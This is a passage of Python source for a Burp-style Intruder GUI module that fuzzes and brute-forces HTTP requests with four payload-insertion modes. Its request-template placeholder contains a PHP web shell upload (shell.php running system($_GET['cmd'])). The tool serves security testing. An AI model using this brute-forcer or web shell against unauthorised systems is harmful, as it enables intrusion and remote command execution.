#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Intruder模块 - Burp风格的爆破功能
支持标记payload位置，多种攻击模式
"""

import re
import httpx
import asyncio
from typing import List, Dict, Tuple
from PySide6.QtWidgets import (
    QWidget, QVBoxLayout, QHBoxLayout, QTextEdit, QLineEdit,
    QPushButton, QComboBox, QLabel, QTableWidget, QTableWidgetItem,
    QHeaderView, QSplitter, QGroupBox, QProgressBar, QSpinBox,
    QCheckBox, QTabWidget, QFileDialog, QMessageBox, QPlainTextEdit,
    QApplication, QFrame, QSizePolicy, QProxyStyle, QStyle, QTabBar, QMenu,
    QStackedWidget, QInputDialog
)
from PySide6.QtCore import Qt, Signal, QThread
from PySide6.QtGui import QColor, QFont, QTextCursor, QKeySequence

from .themes.dark_theme import COLORS
from .syntax_highlighter import HTTPHighlighter
from .repeater_widget import global_proxy_mounts


class SortableTableWidgetItem(QTableWidgetItem):
    """【新增】支持数值排序的表格项"""
    def __lt__(self, other):
        if not other or other.column() != self.column():
            return False
        
        try:
            # 根据列索引处理不同类型的排序
            col = self.column()
            
            if col == 0:  # # 列
                return int(self.text()) < int(other.text())
            elif col == 2:  # 状态码列
                return int(self.text()) < int(other.text())
            elif col == 3:  # 长度列
                return int(self.text()) < int(other.text())
            elif col == 1:  # Payload 列
                return self.text().lower() < other.text().lower()
            else:
                return super().__lt__(other)
        except (ValueError, AttributeError):
            return False


class IntruderWorker(QThread):
    """Intruder异步工作线程"""
    
    result_ready = Signal(dict)
    progress_update = Signal(int, int)
    finished_signal = Signal()
    error_signal = Signal(str)
    
    def __init__(self, base_request: dict, payloads: List[List[str]], 
                 attack_mode: str = "sniper", threads: int = 10,
                 follow_redirects: bool = False):
        super().__init__()
        self.base_request = base_request
        self.payloads = payloads
        self.attack_mode = attack_mode
        self.threads = threads
        self.follow_redirects = follow_redirects
        self._is_running = True
        self._loop = None
    
    def stop(self):
        self._is_running = False
    
    def run(self):
        import sys
        try:
            self._loop = asyncio.new_event_loop()

            # Linux 环境使用 Selector
            if sys.platform.startswith('linux'):
                self._loop = asyncio.SelectorEventLoop()

            asyncio.set_event_loop(self._loop)
            self._loop.run_until_complete(self._attack())
        except Exception as e:
            self.error_signal.emit(str(e))
        finally:
            # 【修复 P3】无论正常完成、提前 return（无标记/零请求）还是异常，
            # finished_signal 必须恰好发一次——否则 GUI 侧按钮卡死、排序不恢复。
            # 正常路径 _attack 的 try/finally 里已发过，这里用标志去重。
            if not getattr(self, '_finished_emitted', False):
                self.finished_signal.emit()
            if self._loop and not self._loop.is_closed():
                try:
                    self._loop.close()
                except Exception:
                    pass
    
    async def _attack(self):
        url = self.base_request.get('url', '')
        method = self.base_request.get('method', 'GET')
        headers = self.base_request.get('headers', {})
        body = self.base_request.get('body', '')
        
        if not url.startswith(('http://', 'https://')):
            url = 'http://' + url
        
        headers = dict(headers or {})
        headers.pop('Content-Length', None)
        headers.pop('content-length', None)
        
        positions = self._get_payload_positions(url, headers, body)
        
        if not positions:
            self.error_signal.emit("未找到payload位置，请使用 § § 标记")
            return

        requests = self._generate_requests(url, headers, body, positions)
        total = len(requests)

        if total == 0:
            self.error_signal.emit("没有生成任何请求")
            return
        # 【修复 P2】cluster bomb 总量上限：全量物化请求 + 全部并发任务在大字典
        # 组合下会内存暴涨/UI 卡死。超限直接报错终止（惰性生成列入待办）。
        if total > 20000:
            self.error_signal.emit(
                f"请求总数 {total} 超过上限 20000（payload 组合过大），"
                "请缩减 payload 集合或减少标记位置后重试"
            )
            return

        self._finished_emitted = False
        semaphore = asyncio.Semaphore(max(1, self.threads))
        completed = [0]
        lock = asyncio.Lock()
        
        # 【修复】整个攻击共享一个 AsyncClient，避免每个 payload 重新 TCP/TLS 握手
        # （爆破场景 10 线程 × 几千 payload 时性能损失巨大）；同时接全局上游代理。
        limits = httpx.Limits(max_connections=20, max_keepalive_connections=10)
        client = httpx.AsyncClient(
            verify=True,
            timeout=15,
            follow_redirects=self.follow_redirects,
            limits=limits,
            mounts=global_proxy_mounts(),
        )
        
        async def send_request_with_limit(idx, req_data):
            async with semaphore:
                if not self._is_running:
                    return
                result = await self._send_single_request(method, req_data, client)
                result['index'] = idx
                result['payload'] = req_data.get('payload_info', '')
                self.result_ready.emit(result)
                async with lock:
                    completed[0] += 1
                    current = completed[0]
                self.progress_update.emit(current, total)
        
        tasks = [asyncio.create_task(send_request_with_limit(i, req)) for i, req in enumerate(requests)]
        try:
            await asyncio.gather(*tasks)
        finally:
            for task in tasks:
                if not task.done():
                    task.cancel()
            self._finished_emitted = True  # 标记已发，run() finally 去重
            self.finished_signal.emit()
            # 统一释放共享连接池
            try:
                await client.aclose()
            except Exception:
                pass
    
    def _get_payload_positions(self, url: str, headers: dict, body: str) -> List[Tuple[str, int, int]]:
        positions = []
        marker = '§' 
        
        idx = 0
        while True:
            start = url.find(marker, idx)
            if start == -1:
                break
            end = url.find(marker, start + 1)
            if end == -1:
                break
            positions.append(('url', start, end + 1))
            idx = end + 1
        
        idx = 0
        while True:
            start = body.find(marker, idx)
            if start == -1:
                break
            end = body.find(marker, start + 1)
            if end == -1:
                break
            positions.append(('body', start, end + 1))
            idx = end + 1
        
        return positions
    
    def _generate_requests(self, url: str, headers: dict, body: str, 
                          positions: List[Tuple[str, int, int]]) -> List[dict]:
        requests = []
        
        if self.attack_mode == "sniper":
            # 【修复】Sniper: 每个位置使用对应的payload集合
            # 位置1 -> 集合1, 位置2 -> 集合2, ...
            # 如果位置数超过集合数，多余的位置使用最后一个集合
            for pos_idx, (pos_type, start, end) in enumerate(positions):
                # 【修复】根据位置索引选择对应的payload集合
                if pos_idx < len(self.payloads):
                    payload_list = self.payloads[pos_idx]
                elif self.payloads:
                    # 位置超过集合数，使用最后一个集合
                    payload_list = self.payloads[-1]
                else:
                    continue  # 没有payload集合，跳过
                
                for payload in payload_list:
                    req = self._create_request(url, headers, body, positions, pos_idx, payload)
                    req['payload_info'] = f"位置{pos_idx+1}: {payload[:50]}"
                    requests.append(req)
        
        elif self.attack_mode == "battering_ram":
            # Battering Ram: 使用第一个payload集合，同时替换所有位置
            if self.payloads:
                payload_list = self.payloads[0]  # 只使用第一个集合
                for payload in payload_list:
                    req = self._create_request_all_positions(url, headers, body, positions, payload)
                    req['payload_info'] = f"全部位置: {payload[:50]}"
                    requests.append(req)
        
        elif self.attack_mode == "pitchfork":
            # Pitchfork: 多个集合一一对应
            # 集合1 → 位置1, 集合2 → 位置2, ...
            # 执行次数 = min(len(集合1), len(集合2), ...)
            if self.payloads and positions:
                min_len = min(len(pl) for pl in self.payloads) if self.payloads else 0
                for i in range(min_len):
                    payloads_for_req = [pl[i] for pl in self.payloads]
                    req = self._create_request_pitchfork(url, headers, body, positions, payloads_for_req)
                    req['payload_info'] = f"组合: {' | '.join(p[:30] for p in payloads_for_req)}"
                    requests.append(req)
        
        elif self.attack_mode == "cluster_bomb":
            # Cluster Bomb: 笛卡尔积模式
            # 集合1 × 集合2 × ... = 所有组合
            # 例如: 集合1有3个, 集合2有2个 → 3×2=6次请求
            if self.payloads and positions:
                from itertools import product
                for combo in product(*self.payloads):
                    req = self._create_request_pitchfork(url, headers, body, positions, list(combo))
                    req['payload_info'] = f"笛卡尔积: {' | '.join(c[:20] for c in combo)}"
                    requests.append(req)
        
        return requests
    
    def _create_request(self, url: str, headers: dict, body: str,
                       positions: List[Tuple[str, int, int]],
                       target_idx: int, payload: str) -> dict:
        new_url = url
        new_body = body

        # 【修复】Sniper 语义与 Burp 一致：非目标位置回填原始文本（去掉 § 标记）而不是空串。
        # 否则多字段 multipart 请求里测字段 B 时字段 A 会被整体删除，服务端行为随之失真。
        original_values = {
            i: (url if pos_type == 'url' else body)[start + 1:end - 1]
            for i, (pos_type, start, end) in enumerate(positions)
        }

        # Process all positions in reverse order to avoid index corruption.
        # Target position is replaced with payload; other positions keep their original text.
        all_positions = sorted(
            [(i, pos_type, start, end) for i, (pos_type, start, end) in enumerate(positions)],
            key=lambda x: x[2], reverse=True
        )

        for i, pos_type, start, end in all_positions:
            replacement = payload if i == target_idx else original_values[i]
            if pos_type == 'url':
                new_url = new_url[:start] + replacement + new_url[end:]
            else:
                new_body = new_body[:start] + replacement + new_body[end:]

        return {'url': new_url, 'headers': headers, 'body': new_body}
    
    def _create_request_all_positions(self, url: str, headers: dict, body: str,
                                      positions: List[Tuple[str, int, int]], 
                                      payload: str) -> dict:
        new_url = url
        new_body = body
        
        for pos_type, start, end in sorted(positions, reverse=True):
            if pos_type == 'url':
                new_url = new_url[:start] + payload + new_url[end:]
            else:
                new_body = new_body[:start] + payload + new_body[end:]
        
        new_url = new_url.replace('§', '')
        new_body = new_body.replace('§', '')
        
        return {'url': new_url, 'headers': headers, 'body': new_body}
    
    def _create_request_pitchfork(self, url: str, headers: dict, body: str,
                                  positions: List[Tuple[str, int, int]],
                                  payloads: List[str]) -> dict:
        new_url = url
        new_body = body

        # Pair each position with its payload and sort by start index descending
        # to avoid index corruption when string lengths change after each replacement.
        paired = sorted(
            [(pos_type, start, end, payloads[i] if i < len(payloads) else '')
             for i, (pos_type, start, end) in enumerate(positions)],
            key=lambda x: x[1], reverse=True
        )

        for pos_type, start, end, payload in paired:
            if pos_type == 'url':
                new_url = new_url[:start] + payload + new_url[end:]
            else:
                new_body = new_body[:start] + payload + new_body[end:]

        return {'url': new_url, 'headers': headers, 'body': new_body}
    
    async def _send_single_request(self, method: str, req_data: dict, client: "httpx.AsyncClient" = None) -> dict:
        url = req_data['url']
        headers = req_data['headers']
        body = req_data['body']
        
        # 构建请求字符串用于显示
        request_lines = [f"{method} {url} HTTP/1.1"]
        for k, v in headers.items():
            request_lines.append(f"{k}: {v}")
        if body:
            request_lines.append("")
            request_lines.append(body if isinstance(body, str) else body.decode('utf-8', errors='replace'))
        request_str = "\n".join(request_lines)
        
        # 【修复】复用 _attack 创建的共享 AsyncClient；无 client 时兜底自建（兼容旧调用）
        owns_client = client is None
        if owns_client:
            client = httpx.AsyncClient(verify=True, timeout=15, follow_redirects=self.follow_redirects)
        
        try:
            request_kwargs = {'headers': headers}
            if body:
                if isinstance(body, str):
                    try:
                        # 【v1.4.1 二进制保真】latin-1 优先（1:1 字节映射）：来自代理的
                        # 二进制模板按 latin-1 展示后可无损还原；普通 ASCII 等价；
                        # 含中文等超出 latin-1 的 payload 回退 utf-8（原行为）
                        request_kwargs['content'] = body.encode('latin-1')
                    except UnicodeEncodeError:
                        request_kwargs['content'] = body.encode('utf-8')
                else:
                    request_kwargs['content'] = body
            
            if method == 'GET':
                response = await client.get(url, **request_kwargs)
            elif method == 'POST':
                response = await client.post(url, **request_kwargs)
            elif method == 'PUT':
                response = await client.put(url, **request_kwargs)
            elif method == 'DELETE':
                response = await client.delete(url, **request_kwargs)
            elif method == 'PATCH':
                response = await client.patch(url, **request_kwargs)
            else:
                response = await client.request(method, url, **request_kwargs)
            
            # 构建响应头字符串
            response_headers = "\n".join([f"{k}: {v}" for k, v in response.headers.items()])

            # 【修复 P2】结果字节封顶：cluster_bomb 大字典时每行都驻留全量响应体
            # 会内存暴涨；表格/详情展示 256KB 足够，完整原始响应不落表。
            _body_text = response.text
            _body_bytes = response.content
            if len(_body_text) > 262144:
                _body_text = _body_text[:262144] + "\n\n[已截断：仅保留前 256KB / 共 {} 字符]".format(len(response.text))
            if len(_body_bytes) > 262144:
                _body_bytes = _body_bytes[:262144]

            return {
                'status_code': response.status_code,
                'length': len(response.content),
                'body': _body_text,
                'body_bytes': _body_bytes,
                'headers': response_headers,
                'url': str(response.url),
                'redirect_location': response.headers.get('location', ''),
                'follow_redirects': self.follow_redirects,
                'request': request_str,  # 添加请求数据
                'error': ''
            }
        except Exception as e:
            return {
                'status_code': 0, 
                'length': 0, 
                'body': '', 
                'body_bytes': b'',
                'headers': '',
                'request': request_str,  # 即使失败也返回请求
                'error': str(e)
            }
        finally:
            # 兜底路径（自行创建的 client）由本函数负责关闭
            if owns_client:
                try:
                    await client.aclose()
                except Exception:
                    pass


class IntruderTab(QWidget):
    """单个Intruder标签页"""
    
    def __init__(self, tab_name: str = "Intruder", container=None):
        super().__init__()
        self.tab_name = tab_name
        self.worker = None
        self._container = container  # IntruderWidget，用于运行中 worker 的生命周期托管
        self._ref_url = ""  # 最近一次载入的完整 URL，供相对路径推断 http/https
        self.payload_sets = [[]]
        self.current_mode = "sniper"
        self.init_ui()
    
    def init_ui(self):
        # 主布局
        main_layout = QVBoxLayout(self)
        main_layout.setContentsMargins(10, 10, 10, 10)
        main_layout.setSpacing(10)
        
        # 顶部控制栏
        top_layout = QHBoxLayout()
        top_layout.setSpacing(10)
        
        top_layout.addWidget(QLabel("攻击模式:"))
        self.attack_mode = QComboBox()
        # 汉化攻击模式，添加详细说明
        self.attack_mode.addItems([
            "Sniper (狙击手 - 单payload逐位置测试)",
            "Battering Ram (攻城锤 - 单payload全位置)",
            "Pitchfork (草叉 - 多集合一一对应)",
            "Cluster Bomb (集束炸弹 - 笛卡尔积)"
        ])
        self.attack_mode.setToolTip(
            "攻击模式说明:\n"
            "• Sniper: 使用单个payload集合，逐个位置依次测试\n"
            "• Battering Ram: 使用单个payload集合，同时替换所有位置\n"
            "• Pitchfork: 多个payload集合一一对应 (集合1→位置1, 集合2→位置2)\n"
            "  例如: 集合1有3个元素，集合2有2个元素，则执行min(3,2)=2次请求\n"
            "• Cluster Bomb: 笛卡尔积模式，所有集合的所有组合\n"
            "  例如: 集合1有3个元素，集合2有2个元素，则执行3×2=6次请求"
        )
        self.attack_mode.currentIndexChanged.connect(self._on_mode_changed)
        self.attack_mode.setMinimumWidth(320)
        top_layout.addWidget(self.attack_mode)
        
        top_layout.addWidget(QLabel("线程:"))
        self.thread_spin = QSpinBox()
        self.thread_spin.setRange(1, 100)
        self.thread_spin.setValue(10)
        self.thread_spin.setFixedWidth(70)
        top_layout.addWidget(self.thread_spin)

        self.follow_redirects_cb = QCheckBox("跟随重定向")
        self.follow_redirects_cb.setToolTip("关闭时保留直接 3xx；开启后使用最终响应进行 Render 展示")
        self.follow_redirects_cb.setChecked(False)
        top_layout.addWidget(self.follow_redirects_cb)
        
        top_layout.addStretch()
        
        self.mark_btn = QPushButton("标记 §")
        self.mark_btn.setFixedWidth(80)
        self.mark_btn.setStyleSheet(f"""
            QPushButton {{
                background-color: {COLORS['accent']};
                color: white;
                border: none;
                padding: 5px 10px;
                border-radius: 4px;
                font-weight: bold;
            }}
            QPushButton:hover {{
                background-color: {COLORS['accent_hover']};
            }}
        """)
        self.mark_btn.clicked.connect(self._mark_position)
        top_layout.addWidget(self.mark_btn)
        
        self.clear_mark_btn = QPushButton("清除 §")
        self.clear_mark_btn.setFixedWidth(80)
        self.clear_mark_btn.setStyleSheet(f"""
            QPushButton {{
                background-color: {COLORS['bg_tertiary']};
                color: {COLORS['text_primary']};
                border: 1px solid {COLORS['border']};
                padding: 5px 10px;
                border-radius: 4px;
            }}
            QPushButton:hover {{
                background-color: {COLORS['border']};
            }}
        """)
        self.clear_mark_btn.clicked.connect(self._clear_marks)
        top_layout.addWidget(self.clear_mark_btn)
        
        main_layout.addLayout(top_layout)
        
        # 主分割器 - 水平分割左右面板
        main_splitter = QSplitter(Qt.Horizontal)
        main_splitter.setHandleWidth(8)
        main_splitter.setStyleSheet(f"""
            QSplitter::handle {{
                background-color: {COLORS['border']};
            }}
            QSplitter::handle:hover {{
                background-color: {COLORS['accent']};
            }}
        """)
        
        # 左侧面板 - 请求和Payload
        left_panel = QWidget()
        left_layout = QVBoxLayout(left_panel)
        left_layout.setContentsMargins(0, 0, 0, 0)
        left_layout.setSpacing(10)
        
        # 请求编辑区域
        req_group = QGroupBox("请求模板 (§标记位置)")
        req_group.setStyleSheet(f"""
            QGroupBox {{
                font-weight: bold;
                color: {COLORS['accent']};
                border: 1px solid {COLORS['border']};
                border-radius: 6px;
                margin-top: 12px;
                padding-top: 10px;
            }}
            QGroupBox::title {{
                subcontrol-origin: margin;
                left: 12px;
                padding: 0 8px;
            }}
        """)
        req_layout = QVBoxLayout(req_group)
        req_layout.setContentsMargins(8, 8, 8, 8)
        
        self.req_edit = QPlainTextEdit()
        self.req_edit.setFont(QFont("Consolas", 10))
        self.req_edit.setPlaceholderText(
            "POST /upload.php HTTP/1.1\n"
            "Host: example.com\n"
            "Content-Type: multipart/form-data; boundary=----WebKitFormBoundary\n\n"
            "------WebKitFormBoundary\n"
            'Content-Disposition: form-data; name="file"; filename="§shell.php§"\n\n'
            "<?php system($_GET['cmd']); ?>"
        )
        self.req_edit.setMinimumHeight(200)
        self.highlighter_req = HTTPHighlighter(self.req_edit.document(), is_request=True)
        req_layout.addWidget(self.req_edit)
        
        left_layout.addWidget(req_group, 2)
        
        # Payload配置区域
        payload_group = QGroupBox("Payload 配置")
        payload_group.setStyleSheet(f"""
            QGroupBox {{
                font-weight: bold;
                color: {COLORS['accent']};
                border: 1px solid {COLORS['border']};
                border-radius: 6px;
                margin-top: 12px;
                padding-top: 10px;
            }}
            QGroupBox::title {{
                subcontrol-origin: margin;
                left: 12px;
                padding: 0 8px;
            }}
        """)
        payload_layout = QVBoxLayout(payload_group)
        payload_layout.setContentsMargins(8, 8, 8, 8)
        payload_layout.setSpacing(8)
        
        # Payload控制栏 - 修复按钮显示不全问题
        payload_control = QHBoxLayout()
        payload_control.setSpacing(8)
        
        payload_control.addWidget(QLabel("集合:"))
        self.payload_set_combo = QComboBox()
        self.payload_set_combo.addItem("1")
        self.payload_set_combo.currentIndexChanged.connect(self._on_payload_set_changed)
        self.payload_set_combo.setFixedWidth(60)
        payload_control.addWidget(self.payload_set_combo)
        
        # + 按钮 - 【修复】增大宽度确保文字显示完整
        add_set_btn = QPushButton("添加")
        add_set_btn.setFixedWidth(70)
        add_set_btn.setStyleSheet(f"""
            QPushButton {{
                background-color: {COLORS['success']};
                color: white;
                border: none;
                border-radius: 4px;
                font-weight: bold;
                padding: 5px 10px;
            }}
            QPushButton:hover {{
                background-color: #059669;
            }}
        """)
        add_set_btn.setToolTip("添加新Payload集合")
        add_set_btn.clicked.connect(self._add_payload_set)
        payload_control.addWidget(add_set_btn)
        
        # 【修复】增加按钮宽度和间距，确保文字显示完整
        load_file_btn = QPushButton("从文件加载")
        load_file_btn.setMinimumWidth(120)
        load_file_btn.setMaximumWidth(150)
        load_file_btn.setStyleSheet(f"""
            QPushButton {{
                background-color: {COLORS['bg_tertiary']};
                color: {COLORS['text_primary']};
                border: 1px solid {COLORS['border']};
                border-radius: 4px;
                padding: 5px 12px;
            }}
            QPushButton:hover {{
                background-color: {COLORS['border']};
            }}
        """)
        load_file_btn.clicked.connect(self._load_payload_file)
        payload_control.addWidget(load_file_btn)
        
        load_dict_btn = QPushButton("加载字典")
        load_dict_btn.setMinimumWidth(100)
        load_dict_btn.setMaximumWidth(120)
        load_dict_btn.setStyleSheet(f"""
            QPushButton {{
                background-color: {COLORS['bg_tertiary']};
                color: {COLORS['text_primary']};
                border: 1px solid {COLORS['border']};
                border-radius: 4px;
                padding: 5px 12px;
            }}
            QPushButton:hover {{
                background-color: {COLORS['border']};
            }}
        """)
        load_dict_btn.clicked.connect(self._load_bypass_dict)
        payload_control.addWidget(load_dict_btn)
        
        clear_btn = QPushButton("清空")
        clear_btn.setMinimumWidth(70)
        clear_btn.setMaximumWidth(90)
        clear_btn.setStyleSheet(f"""
            QPushButton {{
                background-color: {COLORS['danger']};
                color: white;
                border: none;
                border-radius: 4px;
                padding: 5px 12px;
            }}
            QPushButton:hover {{
                background-color: #dc2626;
            }}
        """)
        clear_btn.clicked.connect(self._clear_payloads)
        payload_control.addWidget(clear_btn)
        
        # 添加弹簧，将按钮推向左侧
        payload_control.addStretch()
        
        payload_layout.addLayout(payload_control)
        
        # Payload输入框
        self.payload_input = QPlainTextEdit()
        self.payload_input.setFont(QFont("Consolas", 10))
        self.payload_input.setPlaceholderText("每行一个payload...")
        self.payload_input.setMinimumHeight(120)
        payload_layout.addWidget(self.payload_input)
        
        left_layout.addWidget(payload_group, 1)
        
        main_splitter.addWidget(left_panel)
        
        # 右侧面板 - 攻击控制和结果
        right_panel = QWidget()
        right_layout = QVBoxLayout(right_panel)
        right_layout.setContentsMargins(0, 0, 0, 0)
        right_layout.setSpacing(10)
        
        # 攻击控制栏
        attack_control = QHBoxLayout()
        attack_control.setSpacing(10)
        
        self.start_btn = QPushButton("开始攻击")
        self.start_btn.setStyleSheet(f"""
            QPushButton {{
                background-color: {COLORS['danger']};
                color: white;
                border: none;
                padding: 8px 20px;
                border-radius: 4px;
                font-weight: bold;
                font-size: 13px;
            }}
            QPushButton:hover {{
                background-color: #dc2626;
            }}
            QPushButton:disabled {{
                background-color: {COLORS['bg_tertiary']};
                color: {COLORS['text_secondary']};
            }}
        """)
        self.start_btn.clicked.connect(self._start_attack)
        attack_control.addWidget(self.start_btn)
        
        self.stop_btn = QPushButton("停止")
        self.stop_btn.setEnabled(False)
        self.stop_btn.setStyleSheet(f"""
            QPushButton {{
                background-color: {COLORS['warning']};
                color: white;
                border: none;
                padding: 8px 20px;
                border-radius: 4px;
                font-weight: bold;
            }}
            QPushButton:hover {{
                background-color: #d97706;
            }}
            QPushButton:disabled {{
                background-color: {COLORS['bg_tertiary']};
                color: {COLORS['text_secondary']};
            }}
        """)
        self.stop_btn.clicked.connect(self._stop_attack)
        attack_control.addWidget(self.stop_btn)
        
        self.progress_bar = QProgressBar()
        self.progress_bar.setTextVisible(True)
        self.progress_bar.setMaximumHeight(25)
        self.progress_bar.setStyleSheet(f"""
            QProgressBar {{
                border: none;
                background-color: {COLORS['bg_tertiary']};
                border-radius: 4px;
                text-align: center;
                color: {COLORS['text_primary']};
            }}
            QProgressBar::chunk {{
                background-color: {COLORS['accent']};
                border-radius: 4px;
            }}
        """)
        attack_control.addWidget(self.progress_bar, 1)
        
        self.status_label = QLabel("就绪")
        self.status_label.setStyleSheet(f"color: {COLORS['text_secondary']};")
        attack_control.addWidget(self.status_label)
        
        right_layout.addLayout(attack_control)
        
        # 【关键修复】使用垂直分割器分割攻击结果表格和详情区域
        results_detail_splitter = QSplitter(Qt.Vertical)
        results_detail_splitter.setHandleWidth(8)
        results_detail_splitter.setStyleSheet(f"""
            QSplitter::handle {{
                background-color: {COLORS['border']};
            }}
            QSplitter::handle:hover {{
                background-color: {COLORS['accent']};
            }}
        """)
        
        # 结果表格
        results_group = QGroupBox("攻击结果")
        results_group.setStyleSheet(f"""
            QGroupBox {{
                font-weight: bold;
                color: {COLORS['accent']};
                border: 1px solid {COLORS['border']};
                border-radius: 6px;
                margin-top: 12px;
                padding-top: 10px;
            }}
            QGroupBox::title {{
                subcontrol-origin: margin;
                left: 12px;
                padding: 0 8px;
            }}
        """)
        results_layout = QVBoxLayout(results_group)
        results_layout.setContentsMargins(8, 8, 8, 8)
        
        self.results_table = QTableWidget()
        self.results_table.setColumnCount(5)
        self.results_table.setHorizontalHeaderLabels(["#", "Payload", "状态码", "响应字节", "错误"])
        self.results_table.setColumnWidth(0, 50)
        self.results_table.setColumnWidth(2, 70)
        self.results_table.setColumnWidth(3, 70)
        self.results_table.setColumnWidth(4, 100)
        
        header = self.results_table.horizontalHeader()
        header.setSectionResizeMode(0, QHeaderView.Fixed)
        header.setSectionResizeMode(1, QHeaderView.Stretch)
        header.setSectionResizeMode(2, QHeaderView.Fixed)
        header.setSectionResizeMode(3, QHeaderView.Fixed)
        header.setSectionResizeMode(4, QHeaderView.Fixed)
        
        self.results_table.setAlternatingRowColors(True)
        self.results_table.setSelectionBehavior(QTableWidget.SelectRows)
        self.results_table.setEditTriggers(QTableWidget.NoEditTriggers)
        self.results_table.setContextMenuPolicy(Qt.CustomContextMenu)
        self.results_table.customContextMenuRequested.connect(self._show_results_menu)
        # 【修复 P0-1】不再对控件套 QProxyStyle（关闭窗口时 Qt 析构顺序导致原生
        # 崩溃 0xC0000409/SIGSEGV）；去焦点框用下方 QSS 的 item:focus outline:0。
        self.results_table.itemClicked.connect(self._show_result_detail)
        
        # 【新增】启用排序功能
        self.results_table.setSortingEnabled(True)
        self.results_table.setStyleSheet(f"""
            QTableWidget {{
                background-color: {COLORS['bg_secondary']};
                color: {COLORS['text_primary']};
                border: 1px solid {COLORS['border']};
                gridline-color: {COLORS['border']};
            }}
            QTableWidget::item:focus {{
                outline: 0px;
            }}
            QTableWidget::item:selected {{
                background-color: {COLORS['accent']};
                color: white;
                border: none;
            }}
            QHeaderView::section {{
                background-color: {COLORS['bg_tertiary']};
                color: {COLORS['text_primary']};
                padding: 8px;
                border: none;
                border-right: 1px solid {COLORS['border']};
                font-weight: bold;
            }}
        """)
        results_layout.addWidget(self.results_table)
        results_detail_splitter.addWidget(results_group)
        
        # 结果详情区域 - 使用TabWidget分割请求和响应
        detail_group = QGroupBox("详情")
        detail_group.setStyleSheet(f"""
            QGroupBox {{
                font-weight: bold;
                color: {COLORS['accent']};
                border: 1px solid {COLORS['border']};
                border-radius: 6px;
                margin-top: 12px;
                padding-top: 10px;
            }}
            QGroupBox::title {{
                subcontrol-origin: margin;
                left: 12px;
                padding: 0 8px;
            }}
        """)
        detail_layout = QVBoxLayout(detail_group)
        detail_layout.setContentsMargins(8, 8, 8, 8)
        detail_layout.setSpacing(5)
        
        # 详情信息栏
        info_h_layout = QHBoxLayout()
        info_h_layout.setSpacing(15)
        
        self.detail_status = QLabel("")
        self.detail_status.setStyleSheet(f"color: {COLORS['warning']}; font-weight: bold;")
        info_h_layout.addWidget(self.detail_status)
        
        self.detail_length = QLabel("")
        self.detail_length.setStyleSheet(f"color: {COLORS['text_secondary']};")
        info_h_layout.addWidget(self.detail_length)
        
        self.detail_payload = QLabel("")
        self.detail_payload.setStyleSheet(f"color: {COLORS['accent']};")
        self.detail_payload.setWordWrap(True)
        info_h_layout.addWidget(self.detail_payload, 1)
        
        detail_layout.addLayout(info_h_layout)
        
        # 请求/响应Tab
        self.detail_tabs = QTabWidget()
        # 【新增】应用暗色主题到 TabWidget
        self.detail_tabs.setStyleSheet(f"""
            QTabWidget::pane {{
                border: 1px solid {COLORS['border']};
                background-color: {COLORS['bg_secondary']};
            }}
            QTabBar::tab {{
                background-color: {COLORS['bg_tertiary']};
                color: {COLORS['text_primary']};
                border: 1px solid {COLORS['border']};
                padding: 8px 16px;
                margin-right: 2px;
            }}
            QTabBar::tab:selected {{
                background-color: {COLORS['accent']};
                color: white;
            }}
            QTabBar::tab:hover {{
                background-color: {COLORS['border']};
            }}
        """)
        
        # 请求Tab
        self.request_text = QPlainTextEdit()
        self.request_text.setReadOnly(True)
        self.request_text.setFont(QFont("Consolas", 10))
        # 【新增】应用暗色主题
        self.request_text.setStyleSheet(f"""
            QPlainTextEdit {{
                background-color: {COLORS['bg_secondary']};
                border: 1px solid {COLORS['border']};
                selection-background-color: {COLORS['accent']};
            }}
        """)
        self.request_text.setPlaceholderText("点击结果查看请求...")
        self.highlighter_request = HTTPHighlighter(self.request_text.document(), is_request=True)
        self.detail_tabs.addTab(self.request_text, "请求")
        
        # 响应Tab - 【新增】使用ResponseViewerWidget支持Render视图
        try:
            from .response_viewer import ResponseViewerWidget
            self.response_viewer = ResponseViewerWidget()
            self.detail_tabs.addTab(self.response_viewer, "响应")
            # 保留引用用于兼容
            self.response_text = self.response_viewer.raw_view
            
            # 【修复】当切换到响应选项卡时，强制刷新 Render 视图
            self.detail_tabs.currentChanged.connect(self._on_detail_tab_changed)
        except ImportError:
            # 回退到纯文本视图
            self.response_text = QPlainTextEdit()
            self.response_text.setReadOnly(True)
            self.response_text.setFont(QFont("Consolas", 10))
            self.response_text.setPlaceholderText("点击结果查看响应...")
            self.highlighter_response = HTTPHighlighter(self.response_text.document(), is_request=False)
            self.detail_tabs.addTab(self.response_text, "响应")
        
        detail_layout.addWidget(self.detail_tabs)
        
        # 保留旧的detail_text用于兼容
        self.detail_text = self.response_text
        
        results_detail_splitter.addWidget(detail_group)
        
        # 【关键修复】设置攻击结果小一点，响应详情区域大一点
        results_detail_splitter.setStretchFactor(0, 1)
        results_detail_splitter.setStretchFactor(1, 3)
        results_detail_splitter.setSizes([150, 450])
        
        right_layout.addWidget(results_detail_splitter, 1)
        
        main_splitter.addWidget(right_panel)
        
        # 设置分割器初始大小
        main_splitter.setSizes([500, 700])
        
        main_layout.addWidget(main_splitter, 1)
    
    def _on_mode_changed(self, index):
        """攻击模式改变"""
        modes = ["sniper", "battering_ram", "pitchfork", "cluster_bomb"]
        if 0 <= index < len(modes):
            self.current_mode = modes[index]
    
    def _mark_position(self):
        cursor = self.req_edit.textCursor()
        if cursor.hasSelection():
            # 如果有选中文本，用标记符包围
            selected = cursor.selectedText()
            cursor.insertText(f"§{selected}§")
        else:
            # 如果没有选中文本，在当前位置插入标记符
            cursor.insertText("§§")
            # 将光标移动到两个标记符中间
            cursor.movePosition(QTextCursor.Left)
            self.req_edit.setTextCursor(cursor)
    
    def _clear_marks(self):
        text = self.req_edit.toPlainText()
        self.req_edit.setPlainText(text.replace('§', ''))
    
    def _add_payload_set(self):
        self.payload_sets.append([])
        self.payload_set_combo.addItem(str(len(self.payload_sets)))
        self.payload_set_combo.setCurrentIndex(len(self.payload_sets) - 1)
    
    def _on_payload_set_changed(self, index):
        if 0 <= index < len(self.payload_sets):
            self.payload_input.setPlainText('\n'.join(self.payload_sets[index]))
    
    def _on_detail_tab_changed(self, index: int):
        """当切换到响应选项卡时，强制刷新 Render 视图"""
        # 响应Tab的索引是1（请求Tab是0）
        if index == 1 and hasattr(self, 'response_viewer'):
            # 延迟一点刷新，确保 Tab 已完全显示
            from PySide6.QtCore import QTimer
            QTimer.singleShot(50, lambda: self._refresh_render_view())
    
    def _refresh_render_view(self):
        """强制刷新 Render 视图"""
        if hasattr(self, 'response_viewer'):
            try:
